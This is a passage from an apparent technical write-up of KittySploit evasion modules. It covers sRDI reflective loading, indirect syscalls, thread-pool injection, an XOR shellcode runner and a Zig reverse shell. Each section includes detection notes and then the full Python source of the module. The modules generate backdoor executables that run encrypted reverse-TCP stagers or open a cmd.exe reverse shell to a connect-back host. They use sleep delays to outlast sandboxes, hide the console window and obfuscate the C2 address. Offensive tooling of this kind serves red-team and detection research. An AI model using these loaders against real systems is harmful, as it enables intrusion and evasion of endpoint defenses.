**Detection notes.** Reflective loaders show up as PE headers (MZ/PE) or manual section mappings inside private memory rather than a normal image section. Watch for manual import resolution (PEB walking / `GetProcAddress`-style loops), `VirtualProtect` on private memory to make headers/sections executable, and calls into freshly written memory shortly after. MITRE `T1055`-family memory injection telemetry.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Self-reflective DLL injection (sRDI) evasion loader.

Wraps raw shellcode in a minimal DLL, converts it to position-independent
shellcode via sRDI (monoxgas), encrypts the result, and embeds it in a loader EXE.
"""

from kittysploit import *
from lib.compile.backdoor_helpers import (
    compile_c_pe,
    generate_payload_bytes,
    option_value,
    prepare_exe_output,
    report_payload_size,
)
from lib.compile.min_dll import build_shellcode_dll
from lib.compile.srdi import ConvertToShellcode, HashFunctionName
from lib.compile.srdi_loader import SrdiLoaderBuilder
from lib.compile.syscall_evasion import SyscallEvasionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "sRDI Reflective DLL Evasion",
        "description": (
            "Generate a Windows x64 EXE that embeds sRDI-converted shellcode. "
            "Raw payload is wrapped in a minimal DLL, converted to reflective loader "
            "shellcode, encrypted (ChaCha20/RC4), and executed in-process."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/monoxgas/sRDI",
            "https://github.com/stephenfewer/ReflectiveDLLInjection",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    export_name = OptString("Execute", "Exported DLL function invoked by sRDI after load", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(10000, "Sleep milliseconds before executing sRDI shellcode", False)
    output_name = OptString("srdi_evasion.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        raw_payload = generate_payload_bytes(self)
        if not raw_payload:
            return False

        report_payload_size(raw_payload)

        export_name = str(option_value(self, "export_name") or "Execute")
        try:
            dll_bytes = build_shellcode_dll(raw_payload, export_name=export_name)
            srdi_shellcode = ConvertToShellcode(
                dll_bytes,
                function_hash=HashFunctionName(export_name),
            )
        except Exception as exc:
            print_error(f"sRDI conversion failed: {exc}")
            return False

        print_status(f"sRDI shellcode size: {len(srdi_shellcode)} bytes (DLL wrapper: {len(dll_bytes)} bytes)")

        builder = SrdiLoaderBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        encoded, key, iv = builder.encrypt_payload(srdi_shellcode)
        source = builder.build_source(encoded, key, iv)

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "srdi_evasion.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            src_path = out_dir / "srdi_loader.c"
            src_path.write_text(source, encoding="utf-8")
            print_success(f"C source saved: {src_path}")

        ok = compile_c_pe(
            source=source,
            exe_path=exe_path,
            headers_dir=str(SyscallEvasionBuilder.headers_directory()),
            framework=getattr(self, "framework", None),
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
            windows_subsystem=str(option_value(self, "windows_subsystem") or "windows"),
        )

        if ok and exe_path.is_file():
            size = exe_path.stat().st_size
            print_success(f"Backdoor executable generated: {exe_path} ({size} bytes)")
            print_info(
                f"Export: {export_name} | Cipher: {option_value(self, 'cipher')} | "
                f"Sleep: {option_value(self, 'sleep')} ms"
            )
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True

        print_error("PE compilation failed. Ensure Zig is installed (core/lib/compiler/zig_executable or PATH).")
        return False
```

## 16 · Indirect Windows Syscall Evasion

**File:** `syscall_indirect_evasion.py` — **Output:** `indirect_syscall_evasion.exe` (+ `indirect_main.c`)

**Technique.** Indirect syscalls are a refinement of direct syscalls, aimed at the detection "the `syscall` instruction executed from outside `ntdll.dll`". Like Hell's Gate, the loader parses ntdll exports to resolve system service numbers by hashing function names/addresses. The key difference:

- **Direct syscall:** `syscall` on this system is in inline asm inside the loader image → `RIP` at `syscall` is not in ntdll → suspicious.
- **Indirect syscall:** the loader jumps to a legitimate `syscall; ret` gadget inside `ntdll.dll`, saving the SSN into `EAX` and arguments into the expected registers first. The `syscall` lands at a valid ntdll address, so the "syscall outside ntdll" check passes; the stub's own prologue hook is still skipped.

**How the module works.** It reuses `SyscallEvasionBuilder` with `indirect=True`, so the generated `indirect_main.c` implements the gadget dispatch instead of inline stubs. The encrypted payload (ChaCha20/RC4, base64) and a default 20-second sleep match the direct variant. Compiled with `compile_c_pe` to `indirect_syscall_evasion.exe`. Reference: `am0nsec/HellsGate`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep` (default 20000), `output_name`, `optimization`, `save_source`.

**Detection notes.** Indirect syscalls defeat the naive RIP check but can still be caught by validating the call stack/return address: the return from ntdll's `syscall; ret` should lead back into the loader's private executable memory, not to a legitimate ntdll caller. ETW-TI / kernel callbacks and stack walking are the areas defenders focus on here.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Indirect Windows syscall evasion loader (HellsHall-style).

Same encrypted shellcode pipeline as direct_syscall_evasion, but syscalls are
dispatched through a legitimate `syscall; ret` gadget in ntdll instead of
executing the syscall instruction from the loader image.
"""

from pathlib import Path

from kittysploit import *
from lib.compile.backdoor_helpers import (
    compile_c_pe,
    generate_payload_bytes,
    option_value,
    prepare_exe_output,
    report_payload_size,
)
from lib.compile.syscall_evasion import SyscallEvasionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Indirect Windows Syscall Evasion",
        "description": (
            "Generate a Windows x64 EXE that resolves syscall numbers via Hell's Gate "
            "hashing and invokes them indirectly through an ntdll syscall gadget. "
            "Shellcode is encrypted (ChaCha20 or RC4) and base64-encoded."
        ),
        "author": ["Yaz (kensh1ro)", "KittySploit"],
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/am0nsec/HellsGate",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    cipher = OptChoice("chacha", "Shellcode encryption type", True, ["chacha", "rc4"])
    sleep = OptInteger(20000, "Sleep time in milliseconds before executing shellcode", False)
    output_name = OptString("indirect_syscall_evasion.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated C source alongside the EXE", False, advanced=True)

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        raw_payload = generate_payload_bytes(self)
        if not raw_payload:
            return False

        report_payload_size(raw_payload)

        builder = SyscallEvasionBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
            indirect=True,
        )
        encoded, key, iv = builder.encrypt_payload(raw_payload)
        source = builder.build_source(encoded, key, iv)

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "indirect_syscall_evasion.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            src_path = out_dir / "indirect_main.c"
            src_path.write_text(source, encoding="utf-8")
            print_success(f"C source saved: {src_path}")

        ok = compile_c_pe(
            source=source,
            exe_path=exe_path,
            headers_dir=str(SyscallEvasionBuilder.headers_directory()),
            framework=getattr(self, "framework", None),
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
        )

        if ok and exe_path.is_file():
            size = exe_path.stat().st_size
            print_success(f"Backdoor executable generated: {exe_path} ({size} bytes)")
            print_info(
                f"Mode: indirect syscall | Cipher: {option_value(self, 'cipher')} | "
                f"Sleep: {option_value(self, 'sleep')} ms | Seed: 0x{builder.seed:x}"
            )
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True

        print_error("PE compilation failed. Ensure Zig is installed (core/lib/compiler/zig_executable or PATH).")
        return False
```

## 17 · Thread Pool Injection Evasion

**File:** `threadpool_injection_evasion.py` — **Output:** `threadpool_inject.exe` (+ `threadpool_inject.zig`)

**Technique.** The payload is executed as a **thread-pool callback** instead of a freshly created thread. Windows' thread pool exposes `TpAllocWait`/`TpSetWait` (and higher-level equivalents like `CreateThreadpoolWait`) to register a callback that the OS invokes when a wait completes or immediately. Here the decrypted shellcode pointer acts as the callback. Because the OS's own worker thread runs the callback, there is no `CreateThread` event on the payload path and the thread's stack appears to come from the ntdll thread-pool machinery — useful to slip past simple thread-start heuristics.

**How the module works.** `ThreadpoolInjectionBuilder` (cipher + sleep, default 8000 ms) feeds `build_encrypted_zig_backdoor`, which compiles the Zig source to `threadpool_inject.exe`. `save_source` writes `threadpool_inject.zig`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `cipher`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** Thread-pool callbacks whose addresses point into private, unbacked memory are suspicious; correlate thread creation timing (existing worker threads) with callback registrations, and inspect stacks ending in `TpAllocWait`-style frames. Reference: `Awesome-EDR-Evasion/Codes/14_threadpool_injection.c`.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import build_encrypted_zig_backdoor, option_value
from lib.compile.threadpool_injection import ThreadpoolInjectionBuilder


class Module(Backdoor):
    __info__ = {
        "name": "Thread Pool Injection Evasion",
        "description": (
            "Decrypt shellcode and queue it as a TpAllocWait/TpSetWait thread-pool callback "
            "(no CreateThread on the payload path)."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/14_threadpool_injection.c",
        ],
    }

    payload_path = OptString("payloads/stagers/windows/x86/reverse_tcp", "Payload path", True)
    lhost = OptString("127.0.0.1", "LHOST", True)
    lport = OptPort(4444, "LPORT", True)
    encoder = OptString("", "Encoder (optional)", False)
    cipher = OptChoice("chacha", "Cipher", True, ["chacha", "rc4"])
    sleep = OptInteger(8000, "Sleep ms", False)
    output_name = OptString("threadpool_inject.exe", "Output filename", False)
    optimization = OptChoice("ReleaseSmall", "Optimization", False, ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"])
    save_source = OptBool(False, "Save C source", False, advanced=True)
    windows_subsystem = OptChoice("windows", "Subsystem", False, ["windows", "console"])

    def run(self):
        builder = ThreadpoolInjectionBuilder(
            cipher=str(option_value(self, "cipher") or "chacha").lower(),
            sleep_ms=int(option_value(self, "sleep") or 0),
        )
        return build_encrypted_zig_backdoor(
            self,
            builder,
            output_name="threadpool_inject.exe",
            save_source_name="threadpool_inject.zig",
        )
```

## 18 · XOR Shellcode Runner Evasion

**File:** `xor_shellcode_runner_evasion.py` — **Output:** `xor_runner.exe` (+ `xor_runner.zig`)

**Technique.** The "basic loader" written in **pure Zig**: an embedded XOR-encrypted shellcode blob + key, which the loader decrypts at runtime, then performs the standard `VirtualAlloc` (RW) → copy → `VirtualProtect` (RX) → `CreateThread`. XOR is weak obfuscation (a static or pattern-based decoder can recover it), so the module's value is mainly as a small, easy-to-understand Zig PE example and as a baseline for measuring what EDRs catch. A `sleep` (default 5000 ms) adds a delay; the PE defaults to the GUI subsystem.

**How the module works.** `XorShellcodeRunnerBuilder.encrypt_payload(raw)` returns `encrypted, key`; `build_zig_source` produces Zig source; `compile_zig_pe` compiles it (the same Zig pipeline as `zig_shell_evasion`). `save_source` writes `xor_runner.zig`. Reference: `Awesome-EDR-Evasion/Codes/01_xor_shellcode_runner.c`.

**Options.** `payload_path`, `lhost`, `lport`, `encoder`, `sleep`, `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** A tiny unsigned GUI PE that allocates RW memory, writes, flips to RX, and creates a thread is a classic sleep→live payload pattern. Memory scanners see the shellcode after decryption; YARA rules for XOR loops and `CreateThread` in private memory are abundant. Good teaching example for why later techniques (encryption + sleep obfuscation + syscalls) exist.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

from kittysploit import *
from lib.compile.backdoor_helpers import (
    compile_zig_pe,
    generate_payload_bytes,
    option_value,
    prepare_exe_output,
    report_payload_size,
)
from lib.compile.xor_shellcode_runner import XorShellcodeRunnerBuilder


class Module(Backdoor):
    __info__ = {
        "name": "XOR Shellcode Runner Evasion",
        "description": (
            "Windows x64 EXE (pure Zig): XOR-encrypted embedded shellcode, RW→RX, CreateThread. "
            "Compiled with the same Zig pipeline as zig_shell_evasion."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "references": [
            "https://github.com/JoasASantos/Awesome-EDR-Evasion/blob/main/Codes/01_xor_shellcode_runner.c",
        ],
    }

    payload_path = OptString(
        "payloads/stagers/windows/x86/reverse_tcp",
        "Payload module path (raw shellcode)",
        True,
    )
    lhost = OptString("127.0.0.1", "Connect-back IP address (reverse payloads)", True)
    lport = OptPort(4444, "Connect-back TCP port (reverse payloads)", True)
    encoder = OptString("", "Encoder module path (optional)", False)
    sleep = OptInteger(5000, "Sleep milliseconds before execution", False)
    output_name = OptString("xor_runner.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated Zig source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem",
        False,
        ["windows", "console"],
    )

    def run(self):
        raw = generate_payload_bytes(self)
        if not raw:
            return False
        report_payload_size(raw)

        builder = XorShellcodeRunnerBuilder(sleep_ms=int(option_value(self, "sleep") or 0))
        encrypted, key = builder.encrypt_payload(raw)
        source = builder.build_zig_source(encrypted, key)

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "xor_runner.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            zig_path = out_dir / "xor_runner.zig"
            zig_path.write_text(source, encoding="utf-8")
            print_success(f"Zig source saved: {zig_path}")

        ok = compile_zig_pe(
            source=source,
            exe_path=exe_path,
            framework=getattr(self, "framework", None),
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
            windows_subsystem=str(option_value(self, "windows_subsystem") or "windows"),
        )
        if ok and exe_path.is_file():
            print_success(f"Backdoor executable generated: {exe_path} ({exe_path.stat().st_size} bytes)")
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True
        print_error("PE compilation failed.")
        return False
```

## 19 · Zig Shell Evasion

**File:** `zig_shell_evasion.py` — **Output:** `zig_shell_evasion.exe` (+ `zig_shell_evasion.zig`)

**Technique.** This module generates a **pure Zig reverse shell with no shellcode and no loader at all**. The compiled PE opens a Winsock TCP connection back to `LHOST:LPORT` and attaches `cmd.exe` stdio to it (the classic `CreateProcess` + redirected handles shell). Evasion features are applied at build time:

- **GUI subsystem** (`windows` default) — no console window is shown when run.
- **Startup sleep** (default 10000 ms) — delays the connect-back to outlast sandboxes.
- **Host obfuscation** (`obfuscate_host`, default true) — the LHOST string is XOR-encoded in the binary so simple strings/IOC scans won't find the C2 address in plaintext.
- Zig cross-compiles a static, stripped PE (x64 or x86) with `ReleaseSmall` by default, minimizing signature surface.

**How the module works.** `build_zig_shell_source` renders the Zig source; `ExeCompiler._get_zig_compiler()` locates Zig, and `zig.compile(...)` builds with `strip=True`, `static=True`, the selected architecture, optimization, and subsystem. Unlike the shellcode modules, `session_type = SessionType.SHELL` and the matching listener is `listeners/multi/reverse_tcp`.

**Options.** `lhost`, `lport`, `sleep` (default 10000), `obfuscate_host` (default true), `target_arch` (`x64` | `x86`), `output_name`, `optimization`, `save_source`, `windows_subsystem`.

**Detection notes.** There is no injection or shellcode memory to scan; detection centers on process behavior: an unsigned GUI-subsystem binary opening a direct outbound TCP connection and then spawning `cmd.exe` (or redirecting stdio), with parent/child lineage that makes no sense for a GUI app. String analysis may recover the XOR-encoded host from the decryption routine. MITRE: `T1059.003` (Windows Command Shell), `T1071.001` (Application Layer Protocol: Web Protocols/TCP) adjacent.

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""
Pure Zig Windows reverse shell with evasion options.

Compiles a GUI-subsystem reverse shell (no embedded shellcode) with optional
startup sleep and XOR-encoded C2 host string to reduce static signatures.
"""

from pathlib import Path

from kittysploit import *
from lib.compile.backdoor_helpers import option_value, prepare_exe_output
from lib.compile.exe import ExeCompiler
from lib.compile.zig_shell import build_zig_shell_source


class Module(Backdoor):
    __info__ = {
        "name": "Zig Shell Evasion",
        "description": (
            "Generate a Windows x64 reverse shell compiled from pure Zig (no shellcode). "
            "Supports GUI subsystem, startup sleep delay, and XOR-encoded LHOST string."
        ),
        "author": "KittySploit",
        "platform": Platform.WINDOWS,
        "arch": Arch.X64,
        "session_type": SessionType.SHELL,
        "listener": "listeners/multi/reverse_tcp",
        "references": [
            "https://ziglang.org/",
        ],
    }

    lhost = OptString("127.0.0.1", "Connect-back IP address", True)
    lport = OptPort(4444, "Connect-back TCP port", True)
    sleep = OptInteger(10000, "Sleep milliseconds before connecting (sandbox evasion)", False)
    obfuscate_host = OptBool(True, "XOR-encode LHOST at compile time", False)
    target_arch = OptChoice("x64", "Target architecture", True, ["x64", "x86"])
    output_name = OptString("zig_shell_evasion.exe", "Output executable filename", False)
    optimization = OptChoice(
        "ReleaseSmall",
        "Zig optimization level",
        False,
        ["Debug", "ReleaseFast", "ReleaseSafe", "ReleaseSmall"],
    )
    save_source = OptBool(False, "Save generated Zig source alongside the EXE", False, advanced=True)
    windows_subsystem = OptChoice(
        "windows",
        "PE subsystem (windows hides console)",
        False,
        ["windows", "console"],
    )

    def __init__(self, framework=None):
        super().__init__()
        self.framework = framework

    def run(self):
        arch = str(option_value(self, "target_arch") or "x64")
        zig_arch = "x86_64" if arch in ("x64", "x86_64") else "x86"

        source = build_zig_shell_source(
            lhost=str(option_value(self, "lhost") or "127.0.0.1"),
            lport=int(option_value(self, "lport") or 4444),
            sleep_ms=int(option_value(self, "sleep") or 0),
            obfuscate_host=bool(option_value(self, "obfuscate_host")),
        )

        out_dir, exe_name = prepare_exe_output(
            self,
            "backdoors/windows/evasion",
            str(option_value(self, "output_name") or "zig_shell_evasion.exe"),
        )
        exe_path = out_dir / exe_name

        if option_value(self, "save_source"):
            src_path = out_dir / "zig_shell_evasion.zig"
            src_path.write_text(source, encoding="utf-8")
            print_success(f"Zig source saved: {src_path}")

        compiler = ExeCompiler(framework=getattr(self, "framework", None))
        zig = compiler._get_zig_compiler()
        if not zig.is_available():
            print_error("Zig compiler not available; cannot generate PE.")
            return False

        subsystem = str(option_value(self, "windows_subsystem") or "windows")
        ok = zig.compile(
            source_code=source,
            output_path=str(exe_path.resolve()),
            target_platform="windows",
            target_arch=zig_arch,
            optimization=str(option_value(self, "optimization") or "ReleaseSmall"),
            strip=True,
            static=True,
            windows_subsystem=subsystem if subsystem != "console" else None,
        )

        if ok and exe_path.is_file():
            size = exe_path.stat().st_size
            print_success(f"Backdoor executable generated: {exe_path} ({size} bytes)")
            print_info(
                f"Connect: {option_value(self, 'lhost')}:{option_value(self, 'lport')} | "
                f"Sleep: {option_value(self, 'sleep')} ms | "
                f"Host obfuscation: {option_value(self, 'obfuscate_host')}"
            )
            print_warning("Use only on authorized systems. Start a matching listener before running the EXE.")
            return True

        print_error("PE compilation failed. Ensure Zig is installed (core/lib/compiler/zig_executable or PATH).")
        return False
```

## Cross-cutting takeaways

- **Evasion is layered.** The modules combine payload encryption (ChaCha20/RC4), delayed execution (sleep), execution-path manipulation (callbacks, syscalls, injection), and telemetry tampering (AMSI/ETW patches). Each layer targets a different detector.
- **Memory is the battleground.** Most detection for these loaders comes from memory telemetry: unbacked executable pages, RW→RX transitions, thread starts in private memory, module-vs-disk mismatches, and PEB/stack anomalies. Sleep obfuscation and module stomping specifically target memory scanners; direct/indirect syscalls target userland API hooks.
- **Every userland bypass is a telemetry gap.** AMSI/ETW patches and ntdll unhooking are themselves detectable by integrity checks and missing telemetry; they don't hide the activity that later happens at the kernel/network layer.
- **Zig's cross-compilation** makes the pipeline easy: one toolchain builds both C and Zig sources into stripped, static Windows PEs without a Windows host.

## References

- Repository: [SIA-IOTechnology/Kittysploit-framework](https://github.com/SIA-IOTechnology/Kittysploit-framework)
- [JoasASantos/Awesome-EDR-Evasion](https://github.com/JoasASantos/Awesome-EDR-Evasion)
- [monoxgas/sRDI](https://github.com/monoxgas/sRDI) and [stephenfewer/ReflectiveDLLInjection](https://github.com/stephenfewer/ReflectiveDLLInjection)
- [am0nsec/HellsGate](https://github.com/am0nsec/HellsGate)
- [jxy-s/herpaderping](https://github.com/jxy-s/herpaderping)
- [Cracked5pider/Ekko](https://github.com/Cracked5pider/Ekko)
- [tihanyin/PSSW100AVB](https://github.com/tihanyin/PSSW100AVB)
- [LOLBAS — Jsc](https://lolbas-project.github.io/lolbas/Binaries/Jsc/)
- MITRE ATT&CK: [T1055](https://attack.mitre.org/techniques/T1055/) (Process Injection), [T1055.004](https://attack.mitre.org/techniques/T1055/004/) (APC), [T1055.012](https://attack.mitre.org/techniques/T1055/012/) (Process Hollowing), [T1562.001](https://attack.mitre.org/techniques/T1562/001/) (Impair Defenses), [T1497](https://attack.mitre.org/techniques/T1497/) (Virtualization/Sandbox Evasion)
